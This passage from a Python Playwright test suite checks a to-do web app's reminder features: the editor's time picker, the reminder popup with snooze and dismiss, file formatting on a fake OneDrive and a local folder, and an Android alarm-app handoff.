    check("one reminder → a plain scalar, right after due and before repeat", r["oneScalar"])
    check("several → a sorted flow list without duplicates", r["sorted"])
    check("no reminders left → the key is removed", r["removed"])
    check("a task with no reminders never gains remind or remind_text", r["noGain"])
    check("an invalid value → ⚠ and written back untouched", r["badFlag"])
    check("only real YYYY-MM-DD HH:MM values count (never rings otherwise)", r["badNeverRings"])
    check("key order: due, remind, remind_text, repeat, then unknown keys", r["textOrder"])
    check("CRLF files stay CRLF", r["crlfKept"])
    check("unknown keys kept", r["unknownKept"])
    sn = page.evaluate("""() => { const T = __todo, at = (y, mo, d, h, mi, s = 0) => new Date(y, mo - 1, d, h, mi, s).getTime();
      return [T.snoozeTo('10m', '2026-11-14 17:00', at(2026, 11, 14, 17, 0, 40)), T.snoozeTo('1h', '2026-11-14 17:00', at(2026, 11, 14, 23, 30)),
              T.snoozeTo('tomorrow', '2026-03-07 09:00', at(2026, 3, 7, 9, 1)), T.snoozeTo('tomorrow', '2026-10-31 02:30', at(2026, 10, 31, 2, 31))]; }""")
    check("snooze math: 10 min / 1 hour (across midnight) / tomorrow same time (across DST weekends)",
          sn == ["2026-11-14 17:10", "2026-11-15 00:30", "2026-03-08 09:00", "2026-11-01 02:30"], sn)

    # --- the editor's Remind section (phone, demo) ---
    row(page, "Call insurance agent about renewal").locator(".ttl").click()
    page.wait_for_selector("#drawer.open")
    check("Remind section: quick picks, no entries, note hidden until there's a reminder", page.locator("#rmd-picks [data-rq]").count() >= 4 and page.locator("#rmd-list .rmd-in").count() == 0 and page.is_hidden("#rmd-note"))
    page.click("#rmd-picks [data-rq=tmr]"); page.click("#rmd-picks [data-rq='1h']"); page.click("#rmd-picks [data-rq=eve]")
    tmr = page.evaluate("() => { const d = new Date(); d.setDate(d.getDate() + 1); return d.getFullYear() + '-' + String(d.getMonth() + 1).padStart(2, '0') + '-' + String(d.getDate()).padStart(2, '0'); }")
    vals = page.eval_on_selector_all("#rmd-list .rmd-in", "els => els.map(e => e.dataset.v)")
    check("quick picks add entries at once (tomorrow 9:00 AM, in 1 hour, 6:00 PM)", len(vals) == 3 and vals[0] == tmr + " 09:00" and vals[2].endswith(" 18:00"), vals)
    check("quick-pick labels use 12-hour times", "9:00 AM" in page.inner_text("#rmd-picks") and "6:00 PM" in page.inner_text("#rmd-picks"), page.inner_text("#rmd-picks"))
    # + Add reminder… opens HTA's picker; Cancel adds nothing
    page.click("#rmd-picks [data-rq=add]"); page.wait_for_selector("#rpk-bg.on", timeout=3000)
    check("+ Reminder opens the picker: a calendar with Cancel / Set a time", page.locator("#rpk .rpk-day").count() >= 28 and page.is_visible("#rpk [data-p=cancel]") and page.is_visible("#rpk [data-p=next]"))
    page.click("#rpk [data-p=next]")
    check("…then a 12-hour clock: 12 hours on the dial, AM / PM, Back / Cancel / OK", page.locator("#rpk .rpk-dial [data-p^='h:']").count() == 12 and page.is_visible("#rpk [data-p='ap:AM']") and page.is_visible("#rpk [data-p=ok]"))
    page.screenshot(path=str(SHOTS / "44-phone-time-picker.png"))
    page.click("#rpk [data-p=cancel]"); page.wait_for_timeout(200)
    check("…Cancel closes it and adds nothing", page.is_hidden("#rpk-bg") and page.locator("#rmd-list .rmd-in").count() == 3)
    check("the limits note shows once there's a reminder", page.is_visible("#rmd-note") and "next quarter hour" in page.inner_text("#rmd-note") and "force-stopped" in page.inner_text("#rmd-note"))
    check("in 1 hour on a phone that isn't Android-labelled… (warning only < 15 min)", "15 minutes" not in page.inner_text("#rmd-warn"))
    page.locator("#rmd-list .rmd-x").nth(1).click()
    check("✕ removes one entry; the editor is dirty", page.locator("#rmd-list .rmd-in").count() == 2 and page.is_enabled("#d-save"))
    page.fill("#f-rmd-text", "Milk, the big one")
    page.locator("#rmd-list .rmd-in").nth(1).click(); rpk_pick(page, tmr, 7, 17)
    check("tapping an entry opens the picker at its time; OK changes it (7:17 AM: 5-minute dial + 2 × +1)", page.eval_on_selector_all("#rmd-list .rmd-in", "els => els.map(e => e.dataset.v)")[1] == tmr + " 07:17")
    page.locator("#rmd-list .rmd-in").nth(1).click(); page.wait_for_selector("#rpk-bg.on"); page.click("#rpk [data-p=next]"); page.click("#rpk [data-p='h:3']"); page.click("#rpk [data-p=cancel]")
    page.locator("#rmd-list .rmd-in").nth(1).click(); rpk_pick(page, tmr, 7, 15)
    page.click("#d-saveclose"); page.wait_for_timeout(400)
    txt = page.evaluate("() => __fget('call-insurance-agent.md').text")
    check("Save writes remind as a sorted flow list plus remind_text", f"remind: [{tmr} 07:15, {tmr} 09:00]\nremind_text: Milk, the big one\n" in txt, txt)
    cfg = json.loads(page.evaluate("() => __fget('_todo.json').text"))
    check("…and _todo.json moves to format 5 with the first reminder (folders kept)", cfg.get("format") == 5 and cfg.get("folders") == ["Home", "Rental", "School"], cfg)
    row(page, "Call insurance agent about renewal").locator(".row-date").click(); page.wait_for_selector("#modal .dp-list"); items = page.locator("#modal .dp-date").all_inner_texts()
    check("the date popup lists both times", any("7:15 AM" in x for x in items) and any("9:00 AM" in x for x in items), items); page.click("#modal [data-a=cancel]")
    page.screenshot(path=str(SHOTS / "40-phone-reminder-bell.png"))
    row(page, "Call insurance agent about renewal").locator(".ttl").click(); page.wait_for_selector("#drawer.open")
    page.wait_for_timeout(200)
    page.screenshot(path=str(SHOTS / "41-phone-remind-field.png"))
    check("reopened: both entries and the text are back", page.locator("#rmd-list .rmd-in").count() == 2 and page.input_value("#f-rmd-text") == "Milk, the big one")
    page.locator("#rmd-list .rmd-x").first.click(); page.locator("#rmd-list .rmd-x").first.click(); page.fill("#f-rmd-text", "")
    page.click("#d-saveclose"); page.wait_for_timeout(400)
    txt = page.evaluate("() => __fget('call-insurance-agent.md').text")
    check("removing every entry removes the key (and an emptied text)", "remind" not in txt, txt)
    check("…no bell date any more", row(page, "Call insurance agent about renewal").locator(".row-date[data-k=remind]:not(.due-nodue)").count() == 0)
    cfg = json.loads(page.evaluate("() => __fget('_todo.json').text"))
    check("…the folder stays at format 5 (never goes down)", cfg.get("format") == 5)

    # --- the in-app popup ---
    def set_remind(title, lst, text=""):
        page.evaluate("""async ([title, lst, text]) => { localStorage.removeItem('todo.remindSeen'); const t = __todo.all().find(x => x.title === title); t.remind = lst; t.remind_text = text; await __todo.saveTask(t); __todo.render(); }""", [title, lst, text])
    past = page.evaluate("() => { const d = new Date(Date.now() - 30 * 60000); return d.getFullYear() + '-' + String(d.getMonth() + 1).padStart(2, '0') + '-' + String(d.getDate()).padStart(2, '0') + ' ' + String(d.getHours()).padStart(2, '0') + ':' + String(d.getMinutes()).padStart(2, '0'); }")
    later = page.evaluate("() => { const d = new Date(Date.now() + 3 * 3600000); return d.getFullYear() + '-' + String(d.getMonth() + 1).padStart(2, '0') + '-' + String(d.getDate()).padStart(2, '0') + ' ' + String(d.getHours()).padStart(2, '0') + ':' + String(d.getMinutes()).padStart(2, '0'); }")
    set_remind("Call insurance agent about renewal", [past, later], "Get milk")
    page.evaluate("() => __todo.remindTick()"); page.wait_for_selector("#modal .rmd-pop-text", timeout=3000)
    check("a reminder whose time came pops up: the text, the title, marked late", page.inner_text("#modal .rmd-pop-text") == "Get milk" and "Call insurance agent about renewal" in page.inner_text("#modal") and "late" in page.inner_text("#modal"), page.inner_text("#modal")[:200])
    page.screenshot(path=str(SHOTS / "42-phone-reminder-popup.png"))
    page.click("#modal [data-a=dismiss]"); page.wait_for_timeout(400)
    txt = page.evaluate("() => __fget('call-insurance-agent.md').text")
    # (R3-1: the date stays, unless the task has another reminder that day; R3-4 then tidies a day older than the one that counts)
    pd_, ld = past[:10], later[:10]
    check("Dismiss: the reminder is answered in the file (line-level edit)", f"remind: {later if pd_ == ld else '[' + pd_ + ', ' + later + ']'}\nremind_text: Get milk\n" in txt and past not in txt, txt)
    page.evaluate("() => __todo.remindTick()"); page.wait_for_timeout(300)
    check("…and it doesn't pop up again", page.locator("#modal .rmd-pop-text").count() == 0)
    page.evaluate("async () => { const t = __todo.all().find(x => x.title === 'Call insurance agent about renewal'); const d = new Date(Date.now() - 5 * 60000), p = n => String(n).padStart(2, '0'); t.remind = [...t.remind, d.getFullYear() + '-' + p(d.getMonth() + 1) + '-' + p(d.getDate()) + ' ' + p(d.getHours()) + ':' + p(d.getMinutes())]; await __todo.saveTask(t); }")
    page.evaluate("() => __todo.remindTick()"); page.wait_for_selector("#modal .rmd-pop-text", timeout=3000)
    page.click("#modal [data-a=dismiss]"); page.wait_for_timeout(300)
    page.reload(); page.wait_for_selector(".row"); page.wait_for_timeout(800)
    check("a shown reminder isn't shown again after a reload (localStorage note)", page.locator("#modal .rmd-pop-text").count() == 0)
    set_remind("Call insurance agent about renewal", [past], "")
    page.evaluate("() => __todo.remindTick()"); page.wait_for_selector("#modal .rmd-pop-text", timeout=3000)
    check("no reminder text → the title is shown", page.inner_text("#modal .rmd-pop-text") == "Call insurance agent about renewal")
    want10a = page.evaluate("() => __todo.snoozeTo('10m', '')")    # (before and after: the minute may roll over in between)
    page.click("#modal [data-a='s:10m']"); page.wait_for_timeout(400)
    txt = page.evaluate("() => __fget('call-insurance-agent.md').text")
    want10 = page.evaluate("() => __todo.snoozeTo('10m', '')")
    check("Snooze 10 min replaces that entry", (f"remind: {want10}\n" in txt or f"remind: {want10a}\n" in txt) and past not in txt, txt)
    set_remind("Call insurance agent about renewal", [past], "")
    page.evaluate("() => __todo.remindTick()"); page.wait_for_selector("#modal .rmd-pop-text", timeout=3000)
    page.click("#modal [data-a=pick]"); rpk_pick(page, tmr, 6, 5); page.wait_for_timeout(400)
    txt = page.evaluate("() => __fget('call-insurance-agent.md').text")
    check("Pick… (reschedule) replaces that entry with the chosen time", f"remind: {tmr} 06:05\n" in txt, txt)
    set_remind("Call insurance agent about renewal", [past], "")
    page.evaluate("() => __todo.remindTick()"); page.wait_for_selector("#modal .rmd-pop-text", timeout=3000)
    before = page.evaluate("() => __fget('call-insurance-agent.md').text")
    check("the popup has a ✕ at the top right", page.is_visible("#modal .rmd-pop-x"))
    page.click("#modal .rmd-pop-x"); page.wait_for_timeout(300)
    check("✕ closes the popup without doing anything (file unchanged, no popup again on the next check)",
          page.locator("#modal .rmd-pop-text").count() == 0 and page.evaluate("() => __fget('call-insurance-agent.md').text") == before
          and (page.evaluate("() => __todo.remindTick()") or True) and page.wait_for_timeout(300) is None and page.locator("#modal .rmd-pop-text").count() == 0)
    set_remind("Call insurance agent about renewal", [past], "")
    page.evaluate("() => __todo.remindTick()"); page.wait_for_selector("#modal .rmd-pop-text", timeout=3000)
    page.click("#modal [data-a=open]"); page.wait_for_timeout(300)
    check("Open task opens the editor and leaves the reminder", page.is_visible("#drawer.open") and past in page.evaluate("() => __fget('call-insurance-agent.md').text"))
    page.click("#d-close"); page.wait_for_timeout(200)
    row(page, "Call insurance agent about renewal").locator(".row-date[data-k=remind]").click(); page.wait_for_selector("#modal .dp-ans", timeout=3000)
    check("an answered-later reminder: the date popup offers Answer…", page.locator("#modal .dp-ans").count() == 1)
    page.click("#modal .dp-ans"); page.wait_for_selector("#modal .rmd-pop-text", timeout=3000)
    check("…which opens the reminder again", page.inner_text("#modal .rmd-pop-text") == "Call insurance agent about renewal")
    page.click("#modal [data-a=dismiss]"); page.wait_for_timeout(300)
    # done / archived never ring
    set_remind("Call insurance agent about renewal", [past], "")
    page.evaluate("async () => { const t = __todo.all().find(x => x.title === 'Call insurance agent about renewal'); t.status = 'done'; t.completed = '2026-11-14'; await __todo.saveTask(t); __todo.render(); localStorage.removeItem('todo.remindSeen'); await __todo.remindTick(); }")
    page.wait_for_timeout(300)
    check("a done task never rings", page.locator("#modal .rmd-pop-text").count() == 0)
    page.evaluate("async () => { const t = __todo.all().find(x => x.title === 'Call insurance agent about renewal'); t.status = 'open'; t.completed = ''; t.remind = []; await __todo.saveTask(t); __todo.render(); }")
    page.evaluate("async () => { const t = __todo.all().find(x => x.title === 'Call insurance agent about renewal'); t.status = 'open'; t.completed = ''; t.remind = ['2020-01-01 08:00']; await __todo.saveTask(t); __todo.render(); localStorage.removeItem('todo.remindSeen'); await __todo.remindTick(); }")
    page.wait_for_timeout(300)
    check("a reminder more than a day old doesn't pop up late (a red date only; HTA Alarms: the same limit)", page.locator("#modal .rmd-pop-text").count() == 0
          and "due-over" in row(page, "Call insurance agent about renewal").locator(".row-date[data-k=remind]").get_attribute("class"))

    # review fix: a reminder answered while its task is open with unsaved edits never comes back through Save → Overwrite
    page.evaluate("() => { const m = document.querySelector('#modal [data-a=dismiss]'); if (m) m.click(); }"); page.wait_for_timeout(300)
    set_remind("Call insurance agent about renewal", [past], "")
    row(page, "Call insurance agent about renewal").locator(".ttl").click(position={"x": 4, "y": 4})
    page.wait_for_selector("#drawer.open")
    check("(setup) the editor shows the reminder", page.locator("#rmd-list .rmd-in").count() == 1)
    page.fill("#f-title", "Call insurance agent about renewal (edited)")
    page.evaluate("() => __todo.remindTick()"); page.wait_for_selector("#modal .rmd-pop-text", timeout=3000)
    page.click("#modal [data-a=dismiss]"); page.wait_for_timeout(400)
    check("open editor with unsaved edits: a popup Dismiss also leaves the editor's Remind list", page.eval_on_selector_all("#rmd-list .rmd-in", "els => els.map(e => e.dataset.v)") == [past[:10]], page.inner_text("#rmd-list"))
    page.click("#d-saveclose"); page.wait_for_selector("#modal [data-a=over]", timeout=3000); page.click("#modal [data-a=over]"); page.wait_for_timeout(500)
    txt = page.evaluate("() => __fget('call-insurance-agent.md').text")
    check("…Save → Overwrite keeps the edit and doesn't bring the dismissed reminder back", "(edited)" in txt and past not in txt and f"remind: {past[:10]}\n" in txt, txt)
    page.evaluate("async () => { const t = __todo.all().find(x => x.title.endsWith('(edited)')); t.title = 'Call insurance agent about renewal'; await __todo.saveTask(t); __todo.render(); }")
    r = page.evaluate("""() => { const T = __todo, a = { ...T.all()[0], remind:['2026-11-14 08:00'], remind_text:'x' }, b = { ...a, remind:[], remind_text:'' };
      return T.taskDiff(a, b).map(d => d.name); }""")
    check("the conflict dialog lists reminder differences (Reminders, Reminder text)", "Reminders" in r and "Reminder text" in r, r)

    page.evaluate("async () => { const T = __todo; for (const t of T.all()) if (t.remind && t.remind.length){ t.remind = []; t.repeat = t.title === 'Tap a title to open it · tap the box to check it off · tap ⋯ for more' ? '' : t.repeat; await T.saveTask(t); } T.render(); }")
    check("reminders: no page errors (demo)", not errors, errors[:3])
    ctx.close()

    # --- OneDrive (fake Graph): format bump only with the first reminder, If-Match always, two tabs never both pop up ---
    fm = lambda i, title, extra="": f"---\nid: {i}\ntitle: {title}\nstatus: open\norder: 1\n{extra}---\n"
    fg = FakeGraph(FOLDER, {"a.md": fm("t-a", "Alpha"), "b.md": fm("t-b", "Beta"), "_todo.json": '{\n  "format": 4,\n  "folders": [],\n  "keep": 1\n}\n'})
    od = TEST_AUTH + ls_init(**{"todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 300, "todo.everSignedIn": True, "todo.list": ""})
    ctx, page, errors = new_page(browser, midday=True, phone=False, init=od)
    fg.install(page); page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function("__todo.S.store && __todo.S.store.ready === true")
    page.evaluate("async () => { const t = __todo.all().find(x => x.id === 't-a'); t.title = 'Alpha 2'; await __todo.saveTask(t); }")
    check("OneDrive: saving a task without reminders leaves _todo.json at format 4", json.loads(fg.files()["_todo.json"])["format"] == 4)
    row(page, "Beta").locator(".ttl").click(); page.wait_for_selector("#drawer.open")
    page.click("#rmd-picks [data-rq=tmr]")
    check("PC: no warning for tomorrow, and no “Send to HTA Alarms” button (Android only)", page.inner_text("#rmd-warn") == "" and page.is_hidden("#rmd-send"))
    page.click("#rmd-picks [data-rq='1h']")
    soon = page.evaluate("() => { const d = new Date(Date.now() + 5 * 60000); return [d.getFullYear() + '-' + String(d.getMonth() + 1).padStart(2, '0') + '-' + String(d.getDate()).padStart(2, '0'), d.getHours(), d.getMinutes()]; }")
    page.locator("#rmd-list .rmd-in").nth(1).click(); rpk_pick(page, soon[0], soon[1], soon[2])
    check("PC: a reminder < 15 min ahead warns that the phone may ring late", "15 minutes" in page.inner_text("#rmd-warn"), page.inner_text("#rmd-warn"))
    page.screenshot(path=str(SHOTS / "43-pc-remind-field-warning.png"))
    page.click("#d-saveclose"); page.wait_for_timeout(600)
    cfg = json.loads(fg.files()["_todo.json"])
    check("OneDrive: the first reminder bumps _todo.json to format 5, keeping its other keys", cfg.get("format") == 5 and cfg.get("keep") == 1, cfg)
    check("…and the task file has it", "remind: [" in fg.files()["b.md"], fg.files()["b.md"])
    seq = {it["name"]: it["seq"] for it in fg.live()}
    check("…_todo.json was written before the task file", seq["_todo.json"] < seq["b.md"], seq)
    page.evaluate("async () => { const t = __todo.get('t-b'); t.remind = [...t.remind, '2031-01-01 09:00']; await __todo.saveTask(t); }")
    seq2 = {it["name"]: it["seq"] for it in fg.live()}
    check("…later reminder saves don't rewrite _todo.json again", seq2["_todo.json"] == seq["_todo.json"] and seq2["b.md"] > seq["b.md"], (seq, seq2))
    # two tabs on the same folder: only one shows the popup
    past = page.evaluate("() => { const d = new Date(Date.now() - 60000); return d.getFullYear() + '-' + String(d.getMonth() + 1).padStart(2, '0') + '-' + String(d.getDate()).padStart(2, '0') + ' ' + String(d.getHours()).padStart(2, '0') + ':' + String(d.getMinutes()).padStart(2, '0'); }")
    fg.ext_edit("a.md", fm("t-a", "Alpha 2", f"remind: {past}\n"))
    page2 = ctx.new_page(); page2.add_init_script(FIELDS_JS); errors2 = []; page2.on("pageerror", lambda e: errors2.append(str(e))); page2.add_init_script(FGET_JS); page2.add_init_script(od); fg.install(page2)
    page2.goto(APP); page2.wait_for_selector(".row"); page2.wait_for_function("__todo.S.store && __todo.S.store.ready === true")
    page.evaluate("() => __todo.poll(true)"); page.wait_for_timeout(500)
    page2.evaluate("() => __todo.poll(true)"); page2.wait_for_timeout(500)
    page.evaluate("() => { __todo.remindTick(); }"); page2.evaluate("() => { __todo.remindTick(); }")
    page.wait_for_timeout(1200)
    n1, n2 = page.locator("#modal .rmd-pop-text").count(), page2.locator("#modal .rmd-pop-text").count()
    check("two tabs: the reminder pops up in exactly one", n1 + n2 == 1, (n1, n2))
    pg = page if n1 else page2
    # someone dismissed it elsewhere first → our Dismiss finds it gone and writes nothing
    fg.ext_edit("a.md", fm("t-a", "Alpha 2"))
    before = fg.files()["a.md"]
    pg.click("#modal [data-a=dismiss]"); pg.wait_for_timeout(800)
    check("a reminder already dismissed elsewhere: Dismiss re-reads (412), finds it gone and writes nothing", fg.files()["a.md"] == before and "already changed elsewhere" in pg.inner_text("#toast"), pg.inner_text("#toast"))
    fg.ext_edit("a.md", fm("t-a", "Alpha 2", f"remind: {past}\nflavor: x\n"))
    pg.evaluate("() => __todo.poll(true)"); pg.wait_for_timeout(400)
    pg.evaluate("async () => { localStorage.removeItem('todo.remindSeen'); await __todo.remindTick(); }"); pg.wait_for_selector("#modal .rmd-pop-text", timeout=3000)
    want0 = pg.evaluate("() => __todo.snoozeTo('1h', '')")      # (computed before and after the click: the minute may roll over in between)
    pg.click("#modal [data-a='s:1h']"); pg.wait_for_timeout(800)
    want = pg.evaluate("() => __todo.snoozeTo('1h', '')")
    check("OneDrive: Snooze writes only the remind line (flavor and order kept)", fg.files()["a.md"] in (fm("t-a", "Alpha 2", f"remind: {want0}\nflavor: x\n"), fm("t-a", "Alpha 2", f"remind: {want}\nflavor: x\n")), fg.files()["a.md"])
    odd = fm("t-a", "Alpha 2", f"remind: [{past},\n  2031-01-01 09:00]\n# keep this comment\nflavor: 'x'\n")
    fg.ext_edit("a.md", odd)
    pg.evaluate("() => __todo.poll(true)"); pg.wait_for_timeout(400)
    pg.evaluate("async () => { localStorage.removeItem('todo.remindSeen'); await __todo.remindTick(); }"); pg.wait_for_selector("#modal .rmd-pop-text", timeout=3000)
    pg.click("#modal [data-a=dismiss]"); pg.wait_for_timeout(800)
    check("a remind line HTA can't edit line by line (a list over two lines): Dismiss refuses and the file stays byte for byte",
          fg.files()["a.md"] == odd and "can't change safely" in pg.inner_text("#toast"), (fg.files()["a.md"], pg.inner_text("#toast")))
    check("R2-22 on OneDrive: never wrote without If-Match", not fg.violations, fg.violations[:3])
    check("R2-22 on OneDrive: no page errors", not errors and not errors2, (errors + errors2)[:3])
    ctx.close()

    # --- the same data rules on a local folder (FsStore on the browser's private file system) ---
    ctx, page, errors = new_page(browser, midday=True, init=ls_init(**{"todo.source": "demo"}))
    page.goto(APP); page.wait_for_selector(".row")
    r = page.evaluate("""async () => { const T = __todo, root = await navigator.storage.getDirectory();
      try { await root.removeEntry('r222', { recursive:true }); } catch {}
      const dir = await root.getDirectoryHandle('r222', { create:true });
      const put = async (n, t) => { const w = await (await dir.getFileHandle(n, { create:true })).createWritable(); await w.write(t); await w.close(); };
      await put('c.md', '---\\r\\nid: t-c\\r\\ntitle: Gamma\\r\\nstatus: open\\r\\norder: 1\\r\\nweird: 1\\r\\n---\\r\\nbody\\r\\n'); await put('_todo.json', '{"format": 4, "folders": []}');
      await T.useStore(new T.FsStore(dir)); await new Promise(r => setTimeout(r, 400));
      const t = T.all().find(x => x.id === 't-c'); t.remind = ['2030-01-02 03:04']; const ok = await T.saveTask(t);
      const read = async n => (await (await dir.getFileHandle(n)).getFile()).text();
      const c = await read('c.md'), cfg = JSON.parse(await read('_todo.json'));
      const ok2 = await T.remindEdit(T.get('t-c'), l => l.filter(e => e !== '2030-01-02 03:04'));
      return [ok, cfg.format, c.includes('remind: 2030-01-02 03:04\\r\\n') && c.includes('weird: 1\\r\\n'), ok2, (await read('c.md')).includes('remind')]; }""")
    check("local folder: a reminder is saved (CRLF, unknown key kept) and bumps the format to 5", r[:3] == [True, 5, True], r)
    check("local folder: the line-level Dismiss removes it", r[3:] == [True, False], r)
    check("local folder: no page errors", not errors, errors[:3])
    ctx.close()

    # --- Android: the handoff link and the Settings switch ---
    ctx, page, errors = new_page(browser, midday=True, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": ""}))
    page.goto(APP); page.wait_for_selector(".row")
    r = page.evaluate("() => [__todo.IS_ANDROID, __todo.alarmsIntent(), __todo.pokeAlarms(true)]")
    check("Android: the handoff link targets HTA Alarms with a same-page fallback", r[0] is True and r[1].startswith("intent://sync#Intent;scheme=htaalarms;package=io.github.gvd1024.htaalarms;S.browser_fallback_url=")
          and "%23no-hta-alarms" in r[1] and r[1].endswith(";end"), r[1])
    check("…automatic handoff is off until switched on in Settings", r[2] is False)
    row(page, "Call insurance agent about renewal").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.click("#rmd-picks [data-rq=tmr]")
    check("…the Remind section shows “Send to HTA Alarms now” on Android", page.is_visible("#rmd-send"))
    check("…and hides the reminder text and note again when the last reminder is removed", (page.click("#rmd-list .rmd-x") or True) and page.is_hidden("#rmd-send") and page.is_hidden("#rmd-note") and page.is_hidden("#rmd-tl"))
    page.click("#d-close"); page.wait_for_timeout(100)
    if page.locator("#modal [data-a=discard]").count(): page.click("#modal [data-a=discard]")
    page.evaluate("() => { location.hash = 'no-hta-alarms'; }"); page.wait_for_timeout(300)
    check("…when HTA Alarms isn't installed the fallback just shows a note (no reload, hash cleared)", "isn’t installed" in page.inner_text("#toast") and not page.evaluate("location.hash"), page.inner_text("#toast"))
    check("Android checks: no page errors", not errors, errors[:3])
    ctx.close()

# ================================================================ round 3
CLOCK_JS = """(() => { const D = Date, at = %r; let off = D.parse(at + 'Z') - D.now();
  class FD extends D { constructor(...a){ if (a.length) super(...a); else super(D.now() + off); } static now(){ return D.now() + off; } }
  window.Date = FD; window.__shift = ms => { off += ms; }; })();"""


def r3_fm(i, title, extra="", body="", status="open", order=1):
    return f"---\nid: {i}\ntitle: {title}\nstatus: {status}\norder: {order}\n{extra}---\n{body}"


def r3_open(browser, files, *, phone=False, fields=True, now="2026-12-25T10:00:00", fmt=6, folders=(), view="list", **kv):
    """The app on a fake OneDrive with these files, at a set date and time (the context runs in UTC)."""
    fg = FakeGraph(FOLDER, {**files, "_todo.json": json.dumps({"format": fmt, "folders": list(folders)}, indent=2) + "\n"}, raw=True)
    init = CLOCK_JS % now + TEST_AUTH + ls_init(**{"todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 60000, "todo.everSignedIn": True, "todo.list": "", "todo.view2": view, **kv})
    ctx, page, errors = new_page(browser, phone=phone, init=init, tz="UTC", fields=fields)
    fg.install(page); page.goto(APP); page.wait_for_function("__todo.S.store && __todo.S.store.ready === true && !__todo.S.firstFill")
    page.wait_for_timeout(200)
    return ctx, page, errors, fg


def r3_line(fg, name, key):
    """a file's `key:` value as written ('' = no such line)"""
    m = re.search(rf"^{key}: (.*)$", fg.files()[name].split("\n---", 1)[0], re.M)
    return m.group(1) if m else ""


def r3_undo(page):
    page.click("#undo-btn"); page.wait_for_timeout(500)


def test_r31_rules(browser):
    print("\n[28] R3-1 + R3-2: reminder kinds, answers in the file, rebuilds on every due change, repeats and Done")
    F = r3_fm
    REL = "2026-12-29 12:00 due-2@12:00"
    files = {"one.md": F("t-one", "One off", f"due: 2026-12-31\nremind: [2026-12-27, {REL}]\nremind_text: Say this\nflavor: mint\n"),
             "plain.md": F("t-plain", "Plain", "due: 2026-12-31\nremind: 2026-12-28 09:00\n", order=2),
             "none.md": F("t-none", "Nothing", order=3)}
    ctx, page, errors, fg = r3_open(browser, files, fmt=5)
    due = lambda i, d: (page.evaluate("([i, d]) => __todo.setDue(__todo.get(i), d)", [i, d]), page.wait_for_timeout(300))
    page.evaluate("async () => { const t = __todo.get('t-plain'); t.title = 'Plain 2'; await __todo.saveTask(t); }")
    check("a format-5 folder isn't bumped by saving a task with only plain reminders", json.loads(fg.files()["_todo.json"])["format"] == 5)
    puts = lambda: sum(1 for r in fg.requests if r[0] == "PUT")
    n0 = puts(); due("t-one", "2027-01-05")
    check("changing the due date rebuilds the relative reminder, fixed ones stay (one write, plus the bump to format 6)",
          r3_line(fg, "one.md", "remind") == "[2026-12-27, 2027-01-03 12:00 due-2@12:00]" and r3_line(fg, "one.md", "due") == "2027-01-05" and puts() - n0 == 2, (fg.files()["one.md"], puts() - n0))
    check("…the folder is at format 6 and _todo.json was written first", json.loads(fg.files()["_todo.json"])["format"] == 6
          and (lambda q: q["_todo.json"] < q["one.md"])({it["name"]: it["seq"] for it in fg.live()}))
    r3_undo(page)
    check("…Undo brings both back, byte for byte", fg.files()["one.md"] == files["one.md"], fg.files()["one.md"])
    n0 = puts()
    page.evaluate("() => { const t = __todo.get('t-one'); __todo.bumpDate(t, 1); __todo.bumpDate(t, 1); }"); page.wait_for_timeout(1300)
    check("PC arrows move the main date (here the reminder on Dec 27): quick taps are one write", r3_line(fg, "one.md", "remind") == "[2026-12-29, 2026-12-29 12:00 due-2@12:00]" and r3_line(fg, "one.md", "due") == "2026-12-31" and puts() - n0 == 1, fg.files()["one.md"])
    r3_undo(page)
    check("…Undo", fg.files()["one.md"] == files["one.md"], fg.files()["one.md"])
    due("t-one", "2026-12-26")
    check("a rebuilt reminder that lands in the past keeps only its date (then tidied as the older one is not: Dec 24 counts today)", "2026-12-24 due-2@12:00" in r3_line(fg, "one.md", "remind"), fg.files()["one.md"])
    r3_undo(page); due("t-one", "")
    check("removing the due date makes it a fixed reminder at its current date", r3_line(fg, "one.md", "remind") == "[2026-12-27, 2026-12-29 12:00]" and r3_line(fg, "one.md", "due") == "", fg.files()["one.md"])
    r3_undo(page)
    check("…Undo brings the rule back", REL in r3_line(fg, "one.md", "remind"), fg.files()["one.md"])
    # the editor: the list follows the Due field at once; the old date brings it back untouched
    page.evaluate("() => __todo.openDrawer('t-one')"); page.wait_for_selector("#drawer.open")
    vals = lambda: page.eval_on_selector_all("#rmd-list .rmd-in", "els => els.map(e => e.dataset.v)")
    page.evaluate("d => { const f = document.querySelector('#f-due'); f.value = d; f.dispatchEvent(new Event('input', { bubbles:true })); f.dispatchEvent(new Event('change', { bubbles:true })); }", "2027-01-10")
    check("editor: the Remind list follows the Due field", vals() == ["2026-12-27", "2027-01-08 12:00 due-2@12:00"], vals())
    page.evaluate("d => { const f = document.querySelector('#f-due'); f.value = d; f.dispatchEvent(new Event('input', { bubbles:true })); f.dispatchEvent(new Event('change', { bubbles:true })); }", "2026-12-31")
    check("…back to the old date: nothing is changed", vals() == ["2026-12-27", REL] and page.is_disabled("#d-save"), vals())
    page.evaluate("d => { const f = document.querySelector('#f-due'); f.value = d; f.dispatchEvent(new Event('input', { bubbles:true })); f.dispatchEvent(new Event('change', { bubbles:true })); }", "2027-01-10")
    n0 = puts(); page.evaluate("() => __todo.saveDrawer()"); page.wait_for_timeout(500)
    check("…Save writes due and remind together, once", r3_line(fg, "one.md", "remind") == "[2026-12-27, 2027-01-08 12:00 due-2@12:00]" and puts() - n0 == 1, fg.files()["one.md"])
    page.evaluate("() => { document.querySelector('#f-rep').value; __todo.closeDrawer(true); __todo.openDrawer('t-none'); }"); page.wait_for_timeout(200)
    check("R3-2: without a due date the repeat controls are greyed out, with the reason", page.is_disabled("#f-rep") and "needs a due date" in page.inner_text("#f-rep-need"))
    page.fill("#f-due", "2026-12-30")
    check("…with one they work", page.is_enabled("#f-rep") and page.is_hidden("#f-rep-need"))
    page.evaluate("() => __todo.closeDrawer(true)")
    # Done on a one-off
    fg.ext_edit("one.md", files["one.md"]); page.evaluate("() => __todo.poll(true)"); page.wait_for_timeout(400)
    page.evaluate("() => __todo.toggleDone(__todo.get('t-one'))"); page.wait_for_timeout(500)
    check("Done on a one-off removes fixed and relative reminders; remind_text stays", r3_line(fg, "one.md", "remind") == "" and r3_line(fg, "one.md", "remind_text") == "Say this" and r3_line(fg, "one.md", "status") == "done", fg.files()["one.md"])
    r3_undo(page)
